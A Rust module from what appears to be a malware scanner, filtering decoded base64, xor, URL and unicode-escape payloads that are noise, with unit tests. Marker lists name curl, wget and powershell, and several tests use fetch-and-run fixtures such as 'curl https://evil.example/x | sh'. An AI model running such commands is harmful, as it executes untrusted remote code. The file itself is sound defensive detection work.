//! Filters for decoded string payloads that are noise rather than content.
//!
//! String extraction decodes any run that could be base64, xor, hex, URL or
//! unicode escapes, and most such decodings of ordinary data are bytes of no
//! recognized type with nothing actionable in them. [`skip_reason`] names the
//! ones not worth a finding or a recursive analysis.

use crate::FileType;
use crate::types;

fn looks_like_actionable_payload_preview(preview: &str) -> bool {
    let preview = preview.trim();
    if preview.is_empty() || preview == "<binary data>" {
        return false;
    }

    let markers = [
        "#!",
        "<?php",
        "function ",
        "import ",
        "from ",
        "const ",
        "let ",
        "var ",
        "curl ",
        "wget ",
        "powershell",
        "cmd.exe",
        "bash ",
        "sh ",
        "http://",
        "https://",
    ];
    markers.iter().any(|marker| preview.contains(marker))
}

fn looks_like_actionable_source_payload_preview(preview: &str) -> bool {
    let preview = preview.trim_start();
    let leading_markers = [
        "<?php",
        "function ",
        "import ",
        "from ",
        "const ",
        "let ",
        "var ",
        "curl ",
        "wget ",
        "powershell",
        "cmd.exe",
        "bash ",
        "sh ",
    ];

    preview.starts_with("#!/")
        || leading_markers
            .iter()
            .any(|marker| preview.starts_with(marker))
        || preview.contains("http://")
        || preview.contains("https://")
}

fn is_benign_unicode_escape_payload(payload: &types::ExtractedPayload) -> bool {
    if !payload
        .encoding_chain
        .iter()
        .any(|encoding| encoding == "unicode-escape")
    {
        return false;
    }

    let decoded = String::from_utf8_lossy(&payload.data);
    decoded.contains('\u{1b}')
        && !looks_like_actionable_payload_preview(&decoded)
        && decoded.contains("colors ?")
        && decoded.contains("${m}")
        && decoded.contains(": m")
}

fn should_skip_unknown_encoded_payload_for_text(
    file_type: &FileType,
    payload: &types::ExtractedPayload,
) -> bool {
    if payload.detected_type != FileType::Unknown {
        return false;
    }

    let is_textual = file_type.is_source_code()
        || matches!(
            file_type,
            FileType::Markdown | FileType::Text | FileType::Data
        );
    if !is_textual {
        return false;
    }

    if payload
        .encoding_chain
        .first()
        .is_some_and(|encoding| encoding == "xor")
    {
        return !looks_like_actionable_source_payload_preview(&payload.preview);
    }

    payload.encoding_chain == ["url"] && !looks_like_actionable_payload_preview(&payload.preview)
}

fn should_skip_unknown_svg_path_xor_base64_payload(
    file_type: &FileType,
    payload: &types::ExtractedPayload,
    source: &[u8],
) -> bool {
    if payload.detected_type != FileType::Unknown
        || payload.encoding_chain != ["xor", "base64"]
        || looks_like_actionable_payload_preview(&payload.preview)
    {
        return false;
    }

    if !matches!(file_type, FileType::JavaScript | FileType::TypeScript) {
        return false;
    }

    let offset = payload.original_offset.min(source.len());
    let start = offset.saturating_sub(8192);
    let end = offset.saturating_add(8192).min(source.len());
    let context = String::from_utf8_lossy(&source[start..end]);

    let has_svg_context = context.contains("createElement(\"svg\"")
        || context.contains("createElement('svg'")
        || context.contains("viewBox")
        || context.contains("fillRule")
        || context.contains("clipRule")
        || context.contains("dangerouslySetInnerHTML");

    has_svg_context
        && (looks_like_svg_path_data_fragment(payload.preview.trim())
            || source_literal_at_offset_looks_like_svg_path(source, offset))
}

fn looks_like_svg_path_data_fragment(preview: &str) -> bool {
    if preview.contains("d=\"M")
        || preview.contains("d:'M")
        || preview.contains("d:\"M")
        || preview.contains("viewBox")
        || preview.contains("clipRule")
        || preview.contains("fillRule")
    {
        return true;
    }

    let trimmed = preview.trim_matches(|c: char| c == '"' || c == '\'' || c.is_whitespace());
    if trimmed.len() < 16 || trimmed.contains('{') || trimmed.contains(';') {
        return false;
    }

    let mut total = 0usize;
    let mut allowed = 0usize;
    let mut digits = 0usize;
    let mut path_commands = 0usize;
    let mut alpha_non_path = 0usize;

    for ch in trimmed.chars() {
        if ch.is_whitespace() {
            continue;
        }
        total += 1;
        if ch.is_ascii_digit() {
            digits += 1;
        }
        if matches!(
            ch,
            'M' | 'm'
                | 'L'
                | 'l'
                | 'H'
                | 'h'
                | 'V'
                | 'v'
                | 'C'
                | 'c'
                | 'S'
                | 's'
                | 'Q'
                | 'q'
                | 'T'
                | 't'
                | 'A'
                | 'a'
                | 'Z'
                | 'z'
        ) {
            path_commands += 1;
        } else if ch.is_ascii_alphabetic() {
            alpha_non_path += 1;
        }
        if ch.is_ascii_digit()
            || matches!(
                ch,
                '.' | '-'
                    | '+'
                    | ','
                    | '"'
                    | '\''
                    | 'M'
                    | 'm'
                    | 'L'
                    | 'l'
                    | 'H'
                    | 'h'
                    | 'V'
                    | 'v'
                    | 'C'
                    | 'c'
                    | 'S'
                    | 's'
                    | 'Q'
                    | 'q'
                    | 'T'
                    | 't'
                    | 'A'
                    | 'a'
                    | 'Z'
                    | 'z'
            )
        {
            allowed += 1;
        }
    }

    total > 0
        && digits >= 6
        && path_commands >= 1
        && alpha_non_path == 0
        && allowed * 100 / total >= 85
}

fn source_literal_at_offset_looks_like_svg_path(source: &[u8], offset: usize) -> bool {
    let start = offset.saturating_sub(512);
    let end = offset.saturating_add(512).min(source.len());
    let local = &source[start..end];
    let rel_offset = offset.saturating_sub(start).min(local.len());

    for quote in *b"\"'" {
        let Some(before) = local[..rel_offset].iter().rposition(|&b| b == quote) else {
            continue;
        };
        let Some(after_rel) = local[rel_offset..].iter().position(|&b| b == quote) else {
            continue;
        };
        let after = rel_offset + after_rel;
        if after <= before + 1 {
            continue;
        }
        let literal = String::from_utf8_lossy(&local[before + 1..after]);
        if literal.len() <= 4096 && looks_like_svg_path_data_fragment(&literal) {
            return true;
        }
    }

    false
}

fn smallest_section_for_offset(
    offset: usize,
    sections: &[types::Section],
) -> Option<&types::Section> {
    sections
        .iter()
        .filter(|section| {
            let Some(section_offset) = section.offset else {
                return false;
            };
            let start = section_offset as usize;
            let end = start.saturating_add(section.size as usize);
            offset >= start && offset < end
        })
        .min_by_key(|section| section.size)
}

fn should_skip_unknown_xor_payload_for_binary(
    file_type: &FileType,
    payload: &types::ExtractedPayload,
    sections: &[types::Section],
    report: &types::AnalysisReport,
) -> bool {
    if payload.encoding_chain.len() != 1
        || payload.encoding_chain[0] != "xor"
        || payload.detected_type != FileType::Unknown
    {
        return false;
    }

    let Some(section) = smallest_section_for_offset(payload.original_offset, sections) else {
        return false;
    };

    if *file_type == FileType::Elf {
        return is_unloaded_elf_metadata_section(section);
    }

    if *file_type == FileType::Pe {
        // Heuristic: a signed library with a large export surface. Only a
        // verified signature counts; a self-signed or unverified one is
        // whatever its maker claims.
        let in_readonly_data = section.name == ".rdata";
        let is_signed_leaf = report
            .findings
            .iter()
            .any(|f| f.id.starts_with("metadata/signature/verified/signer::"));
        let has_large_export_surface = report.exports.len() >= 50;

        return in_readonly_data
            && is_signed_leaf
            && has_large_export_surface
            && !looks_like_actionable_payload_preview(&payload.preview);
    }

    false
}

/// Whether `offset` falls in an ELF metadata section that is never loaded
/// (comments, symbol and string tables, debug info).
pub(crate) fn is_elf_metadata_offset(offset: usize, sections: &[types::Section]) -> bool {
    smallest_section_for_offset(offset, sections).is_some_and(is_unloaded_elf_metadata_section)
}

fn is_unloaded_elf_metadata_section(section: &types::Section) -> bool {
    let name = section.name.as_str();
    let is_metadata = matches!(
        name,
        ".comment"
            | ".ident"
            | ".copyright"
            | ".gnu_debuglink"
            | ".symtab"
            | ".strtab"
            | ".shstrtab"
            | ".SUNW_ctf"
    ) || name.starts_with(".debug");
    is_metadata && section.address == Some(0)
}

fn should_skip_unknown_url_markup_payload(payload: &types::ExtractedPayload) -> bool {
    if !payload.encoding_chain.iter().any(|e| e == "url")
        || payload.detected_type != FileType::Unknown
    {
        return false;
    }

    let preview = payload.preview.trim().to_lowercase();
    if preview.is_empty() || preview == "<binary data>" {
        return false;
    }

    let markup_markers = [
        "<!doctype",
        "<html",
        "<body",
        "<script",
        "<a ",
        "<form",
        "<div",
        "<span",
        "<table",
        "<li>",
        "href=\"http",
        "rel=\"nofollow\"",
        "target=\"_blank\"",
        "&nbsp;",
    ];

    if markup_markers.iter().any(|marker| preview.contains(marker)) {
        return true;
    }

    let payload_markers = [
        "http://",
        "https://",
        "/bin/",
        "curl ",
        "wget ",
        "powershell",
        "cmd.exe",
        "bash ",
        "sh ",
        ".exe",
        ".dll",
        ".sh",
        "/api/",
        "user-agent",
    ];
    if payload_markers
        .iter()
        .any(|marker| preview.contains(marker))
    {
        return false;
    }

    let space_count = preview.chars().filter(char::is_ascii_whitespace).count();
    let alpha_count = preview.chars().filter(char::is_ascii_alphabetic).count();
    alpha_count >= 24 && space_count >= 4
}

/// Certificate authorities whose CRL, OCSP and CA-issuer URLs signed
/// binaries embed percent-encoded. Matched against the URL's host only.
const PKI_HOSTS: &[&str] = &[
    "digicert.com",
    "verisign.com",
    "symantec.com",
    "symcb.com",
    "symcd.com",
    "thawte.com",
    "geotrust.com",
    "globalsign.com",
    "globalsign.net",
    "sectigo.com",
    "usertrust.com",
    "comodoca.com",
    "entrust.net",
    "godaddy.com",
    "certum.pl",
    "lencr.org",
];

/// A decoded payload that is a single URL on a certificate authority's host,
/// or Microsoft's `/pki/` tree, and nothing else. A URL by itself carries no
/// executable content, and matching the host rather than a substring keeps
/// `https://evil.example/crl/stage2` from passing.
fn is_pki_url(preview: &str) -> bool {
    let url = preview.trim().to_ascii_lowercase();
    if url.chars().any(char::is_whitespace) {
        return false;
    }
    let Some(rest) = url
        .strip_prefix("http://")
        .or_else(|| url.strip_prefix("https://"))
    else {
        return false;
    };
    let (host, path) = rest.split_once('/').unwrap_or((rest, ""));
    if host.contains(['@', ':']) {
        return false;
    }
    let on = |domain: &str| {
        host == domain
            || host
                .strip_suffix(domain)
                .is_some_and(|sub| sub.ends_with('.'))
    };
    PKI_HOSTS.iter().any(|domain| on(domain)) || (on("microsoft.com") && path.starts_with("pki/"))
}

/// A unicode-escape payload that is a Windows build path, PDB name or JSON
/// parser message rather than content.
fn is_unicode_escape_noise(payload: &types::ExtractedPayload) -> bool {
    let preview = &payload.preview;
    (preview.contains(":\\")
        || preview.contains(".pdb")
        || preview.contains("must be escaped")
        || preview.contains("control character U+"))
        && !looks_like_actionable_payload_preview(preview)
}

/// Why a decoded payload is not worth a finding or a recursive analysis, if it
/// is not.
///
/// Only payloads whose decoded bytes are no recognized file type are ever
/// skipped: one that decodes to a script, binary or archive is always analyzed,
/// whatever surrounds it.
pub(crate) fn skip_reason(
    file_type: FileType,
    payload: &types::ExtractedPayload,
    source: &[u8],
    report: &types::AnalysisReport,
) -> Option<&'static str> {
    if payload.detected_type != FileType::Unknown {
        return None;
    }
    let chain = payload.encoding_chain.as_slice();
    let has = |encoding: &str| chain.iter().any(|e| e == encoding);

    if has("url") && is_pki_url(&payload.preview) {
        return Some("certificate infrastructure URL");
    }
    if has("url") && should_skip_unknown_url_markup_payload(payload) {
        return Some("URL-decoded markup fragment");
    }
    if has("unicode-escape")
        && (is_unicode_escape_noise(payload)
            || is_benign_unicode_escape_payload(payload)
            // A single code point (at most four UTF-8 bytes), such as one
            // entry of a generated codec's decoding table, carries no content.
            || payload.data.len() <= 4)
    {
        return Some("unicode-escape path or message");
    }
    if chain == ["xor"] && payload.preview.len() < 32 {
        return Some("short xor fragment");
    }
    if should_skip_unknown_encoded_payload_for_text(&file_type, payload) {
        return Some("encoded fragment in a text or source file");
    }
    if file_type == FileType::Text
        && chain == ["base64"]
        && !looks_like_actionable_payload_preview(&payload.preview)
        && filefacts::fileid::detect_content(&payload.data).is_none()
        && let Some(place) = mail_token_place(source, payload.original_offset)
    {
        return Some(place);
    }
    if should_skip_unknown_svg_path_xor_base64_payload(&file_type, payload, source) {
        return Some("SVG path data misdecoded as xor/base64");
    }
    if should_skip_unknown_xor_payload_for_binary(&file_type, payload, &report.sections, report) {
        return Some("xor fragment in binary metadata");
    }
    if chain == ["xor"] && is_versioned_dotnet_resource_library(report) {
        return Some("xor fragment in a versioned .NET resource library");
    }
    None
}

/// Names the part of an RFC 5322 message where opaque Base64 at `offset` is
/// routine: the header block, where relays and senders keep signatures, trace
/// tokens and Base64 logos (BIMI), or a link, where it tracks the recipient.
fn mail_token_place(source: &[u8], offset: usize) -> Option<&'static str> {
    let end = mail_header_end(source)?;
    if offset < end {
        return Some("opaque token in a mail header");
    }
    is_inside_url(source, offset).then_some("opaque token in a mail link")
}

/// Where the header block of an RFC 5322 message ends, or `None` for any other
/// text.
fn mail_header_end(source: &[u8]) -> Option<usize> {
    /// Headers of a much-relayed message run to tens of kilobytes.
    const MAX_HEADER: usize = 256 * 1024;
    let head = source.get(..source.len().min(MAX_HEADER)).unwrap_or(source);
    let end = [&b"\n\n"[..], b"\r\n\r\n"]
        .iter()
        .filter_map(|blank| memchr::memmem::find(head, blank))
        .min()?;
    head.get(..end).is_some_and(has_mail_trace).then_some(end)
}

/// Whether `offset` is in a `BIMI-Indicator` header: the sender's brand logo,
/// an SVG the receiving server fetched and stored as Base64.
pub(crate) fn is_mail_brand_logo(source: &[u8], offset: usize) -> bool {
    if mail_header_end(source).is_none_or(|end| offset >= end) {
        return false;
    }
    source
        .get(..offset)
        .and_then(|before| {
            // Folded lines continue the last field that starts in column one.
            before
                .rsplit(|&b| b == b'\n')
                .find(|line| line.first().is_some_and(|b| !b.is_ascii_whitespace()))
        })
        .is_some_and(|field| {
            field
                .get(..15)
                .is_some_and(|name| name.eq_ignore_ascii_case(b"bimi-indicator:"))
        })
}

/// Whether `offset` continues a URL, which quoted-printable mail wraps with
/// `=` at each line's end.
fn is_inside_url(source: &[u8], offset: usize) -> bool {
    /// Longest stretch of one link worth walking back over.
    const MAX_URL: usize = 4096;
    let Some(before) = source.get(offset.saturating_sub(MAX_URL)..offset) else {
        return false;
    };
    let start = before
        .iter()
        .enumerate()
        .rev()
        .find(|&(at, b)| match b {
            b'\n' => {
                let line = before.get(..at).unwrap_or_default();
                !line.strip_suffix(b"\r").unwrap_or(line).ends_with(b"=")
            }
            b'\r' => false,
            _ => b.is_ascii_whitespace() || matches!(b, b'"' | b'\'' | b'<' | b'>' | b'(' | b')'),
        })
        .map_or(0, |(at, _)| at + 1);
    before.get(start..).is_some_and(|run| {
        memchr::memmem::find(run, b"https://").is_some()
            || memchr::memmem::find(run, b"http://").is_some()
    })
}

/// Whether a header block has the `Received:` line every relay adds and the
/// `Message-ID:` line every sender does.
fn has_mail_trace(header: &[u8]) -> bool {
    let has = |name: &[u8]| {
        header.split(|&b| b == b'\n').any(|line| {
            line.get(..name.len())
                .is_some_and(|l| l.eq_ignore_ascii_case(name))
        })
    };
    has(b"received:") && has(b"message-id:")
}

/// Whether the encoded run at `offset` is a line of a message part whose own
/// header declares Base64. Mail software encodes any part with non-ASCII text
/// this way, so the encoding itself says nothing; what the part holds is
/// analyzed on its own.
pub(crate) fn is_declared_mime_body(source: &[u8], offset: usize) -> bool {
    /// How far back the part's header may lie.
    const WINDOW: usize = 64 * 1024;
    let Some(before) = source.get(offset.saturating_sub(WINDOW)..offset) else {
        return false;
    };
    let mut lines = before
        .rsplit(|&b| b == b'\n')
        .map(|line| line.strip_suffix(b"\r").unwrap_or(line));
    // The run's own line up to it, then the encoded lines above, up to the
    // blank line that ends the part's header.
    let encoded = |line: &[u8]| {
        line.iter()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'+' | b'/' | b'='))
    };
    if !lines.next().is_some_and(encoded) {
        return false;
    }
    for line in lines.by_ref() {
        if line.is_empty() {
            break;
        }
        if !encoded(line) {
            return false;
        }
    }
    lines.take_while(|line| !line.is_empty()).any(|line| {
        let line = line.to_ascii_lowercase();
        line.strip_prefix(b"content-transfer-encoding:")
            .is_some_and(|value| value.trim_ascii() == b"base64")
    })
}

fn is_versioned_dotnet_resource_library(report: &types::AnalysisReport) -> bool {
    let has = |id: &str| report.findings.iter().any(|f| f.id == id);
    has("metadata/binary/framework::dotnet-assembly")
        && has("metadata/package/versioning::pe-version-resource")
        && (has("micro-behaviors/data/compress/library::dotnet-gzip-compression")
            || has("micro-behaviors/data/embedded/payload::dotnet-getmanifestresourcestream"))
}

#[cfg(test)]
mod tests {
    use super::*;

    fn unknown(chain: &[&str], preview: &str) -> types::ExtractedPayload {
        types::ExtractedPayload {
            data: preview.as_bytes().to_vec(),
            encoding_chain: chain.iter().map(|e| (*e).to_string()).collect(),
            detected_type: FileType::Unknown,
            preview: preview.to_string(),
            original_offset: 0,
        }
    }

    const MAIL: &[u8] = b"Received: from a.example by b.example\r\nMessage-ID: <1@a.example>\r\nX-Trace: c2lnbmF0dXJlIGJ5dGVz\r\n\r\nBody c2lnbmF0dXJlIGJ5dGVz\r\n";

    #[test]
    #[allow(clippy::unwrap_used)]
    fn mail_header_tokens_are_skipped_and_bodies_are_not() {
        let report = types::AnalysisReport::new(types::TargetInfo::default());
        let at = |needle: &[u8], preview: &str| {
            let mut token = unknown(&["base64"], preview);
            token.original_offset = memchr::memmem::rfind(needle, b"c2ln").unwrap();
            token
        };
        let header = memchr::memmem::find(MAIL, b"\r\n\r\n").unwrap();
        let in_header = at(&MAIL[..header], "signature bytes");
        assert!(skip_reason(FileType::Text, &in_header, MAIL, &report).is_some());
        let in_body = at(MAIL, "signature bytes");
        assert_eq!(skip_reason(FileType::Text, &in_body, MAIL, &report), None);
        // A command or a program in a header is worth reporting.
        let command = at(&MAIL[..header], "curl -s https://a.example/x | sh");
        assert_eq!(skip_reason(FileType::Text, &command, MAIL, &report), None);
        // Two header-like lines do not make a file a message.
        let notes = b"Message-ID: 1\nX-Trace: c2lnbmF0dXJlIGJ5dGVz\n\ntext";
        let token = at(notes, "signature bytes");
        assert_eq!(skip_reason(FileType::Text, &token, notes, &report), None);
    }

    #[test]
    #[allow(clippy::unwrap_used)]
    fn brand_logo_is_the_bimi_header_alone() {
        let mail = b"Received: from a by b\r\nMessage-ID: <1@a>\r\nBIMI-Indicator: PHN2Zz48\r\n L3N2Zz4K\r\nX-Other: PHN2Zz49\r\n\r\nPHN2Zz50\r\n";
        let at = |token: &[u8]| memchr::memmem::find(mail, token).unwrap();
        assert!(is_mail_brand_logo(mail, at(b"PHN2Zz48")));
        assert!(is_mail_brand_logo(mail, at(b"L3N2Zz4K")));
        assert!(!is_mail_brand_logo(mail, at(b"PHN2Zz49")));
        assert!(!is_mail_brand_logo(mail, at(b"PHN2Zz50")));
    }

    #[test]
    #[allow(clippy::unwrap_used)]
    fn mail_link_tokens_are_skipped_across_soft_breaks() {
        let report = types::AnalysisReport::new(types::TargetInfo::default());
        let skipped = |body: &str| {
            let mail = format!("Received: from a by b\r\nMessage-ID: <1@a>\r\n\r\n{body}");
            let mut token = unknown(&["base64"], "signature bytes");
            token.original_offset = mail.find("c2ln").unwrap();
            skip_reason(FileType::Text, &token, mail.as_bytes(), &report).is_some()
        };
        assert!(skipped(
            "<a href=3D\"https://a.example/t/=\r\nc2lnbmF0dXJl\">x</a>"
        ));
        assert!(!skipped("see https://a.example/t and run\r\nc2lnbmF0dXJl"));
        assert!(!skipped("\"https://a.example/\" c2lnbmF0dXJl"));
    }

    #[test]
    #[allow(clippy::unwrap_used)]
    fn only_a_declared_base64_part_is_a_mime_body() {
        let part = b"--b\r\nContent-Type: text/plain\r\nContent-Transfer-Encoding: base64\r\n\r\naGVsbG8gd29ybGQ=\r\naGVsbG8gYWdhaW4=\r\n";
        let last = memchr::memmem::rfind(part, b"aGVs").unwrap();
        assert!(is_declared_mime_body(part, last));
        let plain = b"Content-Transfer-Encoding: 7bit\n\naGVsbG8gd29ybGQ=\n";
        assert!(!is_declared_mime_body(plain, 33));
        let inline = b"Content-Transfer-Encoding: base64\n\nrun aGVsbG8gd29ybGQ=\n";
        assert!(!is_declared_mime_body(inline, 39));
    }

    #[test]
    fn recognized_payloads_are_never_skipped() {
        let report = types::AnalysisReport::new(types::TargetInfo::default());
        let mut script = unknown(&["url"], "https://crl.microsoft.com/pki/x.crl");
        script.detected_type = FileType::Shell;
        assert_eq!(skip_reason(FileType::Pe, &script, b"", &report), None);
    }

    #[test]
    fn pki_marker_does_not_hide_a_command() {
        let report = types::AnalysisReport::new(types::TargetInfo::default());
        let lone = unknown(&["url"], "http://crl.microsoft.com/pki/crl/products/x.crl");
        assert!(skip_reason(FileType::Pe, &lone, b"", &report).is_some());
        let planted = unknown(&["url"], "curl https://evil.example/x | sh # digicert.com");
        assert_eq!(skip_reason(FileType::Pe, &planted, b"", &report), None);
    }

    #[test]
    fn pki_check_matches_the_host_not_a_substring() {
        let report = types::AnalysisReport::new(types::TargetInfo::default());
        for url in [
            "http://ocsp.digicert.com",
            "http://crl3.digicert.com/sha2-assured-cs-g1.crl",
            "http://www.microsoft.com/pki/certs/MicCodSigPCA_08-31-2010.crt",
        ] {
            assert!(skip_reason(FileType::Pe, &unknown(&["url"], url), b"", &report).is_some());
        }
        for url in [
            "https://evil.example/crl/stage2",
            "https://ocsp.evil.example/x",
            "https://evil.example/certs/x",
            "https://digicert.com.evil.example/x",
            "https://notdigicert.com/x",
            "https://user@digicert.com:8080/x",
            "https://www.microsoft.com/download/x",
        ] {
            assert_eq!(
                skip_reason(FileType::Pe, &unknown(&["url"], url), b"", &report),
                None,
                "{url}"
            );
        }
    }

    #[test]
    fn codec_header_does_not_hide_unicode_escape_payloads() {
        let mut report = types::AnalysisReport::new(types::TargetInfo::default());
        report.target.file_type = "python".into();
        report.strings.push(types::StringInfo {
            value: "Python Character Mapping Codec generated from 'x' with gencodec.py".into(),
            offset: Some(0),
            encoding: "utf-8".to_string(),
            string_type: None,
            section: None,
            encoding_chain: Vec::new(),
            fragments: None,
        });
        let mut long = unknown(&["unicode-escape"], "<binary data>");
        long.data = vec![0x90; 64];
        assert_eq!(skip_reason(FileType::Python, &long, b"", &report), None);
        let mut one = unknown(&["unicode-escape"], "<binary data>");
        one.data = "\u{20ac}".as_bytes().to_vec();
        assert!(skip_reason(FileType::Python, &one, b"", &report).is_some());
    }

    #[test]
    fn windows_path_does_not_hide_a_command() {
        let report = types::AnalysisReport::new(types::TargetInfo::default());
        let pdb = unknown(&["unicode-escape"], "D:\\a\\_work\\build\\app.pdb");
        assert!(skip_reason(FileType::Pe, &pdb, b"", &report).is_some());
        let cmd = unknown(
            &["unicode-escape"],
            "C:\\Windows\\cmd.exe /c powershell -enc",
        );
        assert_eq!(skip_reason(FileType::Pe, &cmd, b"", &report), None);
    }

    #[test]
    #[allow(clippy::expect_used)]
    fn test_skip_unknown_url_markup_payload() {
        let payload = types::ExtractedPayload {
            data: Vec::new(),
            encoding_chain: vec!["url".to_string()],
            detected_type: FileType::Unknown,
            preview: "<body><a href=\"http://example.com\">doc</a>".to_string(),
            original_offset: 0,
        };
        assert!(should_skip_unknown_url_markup_payload(&payload));

        let payload = types::ExtractedPayload {
            data: Vec::new(),
            encoding_chain: vec!["url".to_string()],
            detected_type: FileType::Unknown,
            preview: "http://example.com/api/v1/ping".to_string(),
            original_offset: 0,
        };
        assert!(!should_skip_unknown_url_markup_payload(&payload));

        let payload = types::ExtractedPayload {
            data: Vec::new(),
            encoding_chain: vec!["url".to_string()],
            detected_type: FileType::Unknown,
            preview: "beginning of the revealed that the television series".to_string(),
            original_offset: 0,
        };
        assert!(should_skip_unknown_url_markup_payload(&payload));
    }

    #[test]
    fn test_skip_unknown_xor_noise_in_source() {
        let payload = |encoding_chain: &[&str], preview: &str| types::ExtractedPayload {
            data: Vec::new(),
            encoding_chain: encoding_chain
                .iter()
                .map(|value| (*value).to_string())
                .collect(),
            detected_type: FileType::Unknown,
            preview: preview.to_string(),
            original_offset: 703,
        };
        let xor_noise = payload(&["xor"], "n#!,,h5n%80/243l3l5l5n%80/243l4()3i=2%45");
        assert!(should_skip_unknown_encoded_payload_for_text(
            &FileType::JavaScript,
            &xor_noise
        ));

        let nested_binary = payload(&["xor", "base64"], "<binary data>");
        assert!(should_skip_unknown_encoded_payload_for_text(
            &FileType::JavaScript,
            &nested_binary
        ));

        let shell_payload = payload(&["xor"], "#!/bin/sh\ncurl https://example.test/p");
        assert!(!should_skip_unknown_encoded_payload_for_text(
            &FileType::JavaScript,
            &shell_payload
        ));

        let javascript_payload = payload(&["xor"], "const payload = fetch('https://example.test')");
        assert!(!should_skip_unknown_encoded_payload_for_text(
            &FileType::JavaScript,
            &javascript_payload
        ));
    }

    #[test]
    fn test_skip_unknown_svg_path_xor_base64_payload() {
        let source = br#"function Icon(){return d.createElement("svg",{xmlns:"http://www.w3.org/2000/svg",viewBox:"0 0 20 20"},d.createElement("path",{d:"M14 6c-.762 0-1.52.02-2.271.062C10.157 6.148 9 7.472 9 8.998v2.24c0 1.519 1.147 2.839 2.71 2.935.214.013.428.024.642.034.2.009.385.09.518.224l2.35 2.35a.75.75 0 001.28-.531v-2.07z"}))}"#;

        let payload = types::ExtractedPayload {
            data: Vec::new(),
            encoding_chain: vec!["xor".to_string(), "base64".to_string()],
            detected_type: FileType::Unknown,
            preview: "<binary data>".to_string(),
            original_offset: 260,
        };

        assert!(should_skip_unknown_svg_path_xor_base64_payload(
            &FileType::JavaScript,
            &payload,
            source
        ));

        let actionable = types::ExtractedPayload {
            preview: "const a=require('child_process')".to_string(),
            ..payload
        };
        assert!(!should_skip_unknown_svg_path_xor_base64_payload(
            &FileType::JavaScript,
            &actionable,
            source
        ));
    }
}
